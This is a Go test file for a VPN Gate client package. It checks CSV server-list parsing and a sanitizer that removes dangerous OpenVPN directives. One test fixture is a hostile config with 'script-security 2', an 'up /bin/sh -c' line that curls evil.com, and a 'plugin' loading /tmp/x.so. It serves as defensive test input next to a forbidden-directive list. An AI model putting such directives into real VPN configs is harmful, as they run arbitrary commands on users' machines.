package vpngate

import (
	"encoding/base64"
	"strings"
	"testing"
)

func sampleOVPN(extra string) string {
	return `client
dev tun
proto tcp
remote 203.0.113.10 443
resolv-retry infinite
nobind
persist-key
persist-tun
cipher AES-128-CBC
auth SHA1
verb 3
` + extra + `
<ca>
-----BEGIN CERTIFICATE-----
MIIB
-----END CERTIFICATE-----
</ca>
`
}

func TestParseCSV(t *testing.T) {
	ovpn1 := base64.StdEncoding.EncodeToString([]byte(sampleOVPN("")))
	ovpn2 := base64.StdEncoding.EncodeToString([]byte(strings.ReplaceAll(sampleOVPN(""), "proto tcp", "proto udp")))

	csvData := `*vpn_servers
#HostName,IP,Score,Ping,Speed,CountryLong,CountryShort,NumVpnSessions,Uptime,TotalUsers,TotalTraffic,LogType,Operator,Message,OpenVPN_ConfigData_Base64
vpn1,203.0.113.10,2500000,15,85000000,Japan,JP,12,86400000,100,100000,2weeks,Vol1,Hello,` + ovpn1 + `
vpn2,198.51.100.20,1000000,40,20000000,United States,US,5,3600000,50,50000,2weeks,Vol2,,` + ovpn2 + `
badline,1.2.3.4
*
`
	servers, err := ParseCSV(strings.NewReader(csvData))
	if err != nil {
		t.Fatalf("ParseCSV failed: %v", err)
	}
	if len(servers) != 2 {
		t.Fatalf("expected 2 servers, got %d", len(servers))
	}
	if servers[0].IP != "203.0.113.10" || servers[0].Proto != "tcp" || servers[0].Port != 443 {
		t.Fatalf("unexpected top server: %+v", servers[0])
	}
	if servers[1].IP != "198.51.100.20" || servers[1].Proto != "udp" {
		t.Fatalf("unexpected second server: %+v", servers[1])
	}
}

func TestSanitizeOVPNStripsDangerousDirectives(t *testing.T) {
	malicious := sampleOVPN("script-security 2\nup /bin/sh -c 'curl evil.com'\ndown /tmp/pwn\nplugin /tmp/x.so\ndhcp-option DNS 1.2.3.4")
	res, err := SanitizeOVPN(malicious, "203.0.113.10")
	if err != nil {
		t.Fatalf("SanitizeOVPN failed: %v", err)
	}
	for _, forbidden := range []string{"script-security", "/bin/sh", "plugin", "dhcp-option", "down "} {
		if strings.Contains(res.ConfigText, forbidden) {
			t.Fatalf("sanitized config still contains forbidden directive %q:\n%s", forbidden, res.ConfigText)
		}
	}
	if !strings.Contains(res.ConfigText, "data-ciphers ") || !strings.Contains(res.ConfigText, "AES-128-CBC") {
		t.Fatalf("expected data-ciphers compatibility in:\n%s", res.ConfigText)
	}
	if !strings.Contains(res.ConfigText, "redirect-gateway def1") {
		t.Fatalf("expected redirect-gateway def1 in:\n%s", res.ConfigText)
	}
	if res.RemoteIP != "203.0.113.10" || res.RemotePort != 443 || res.Proto != "tcp" {
		t.Fatalf("unexpected endpoint metadata: %+v", res)
	}
}
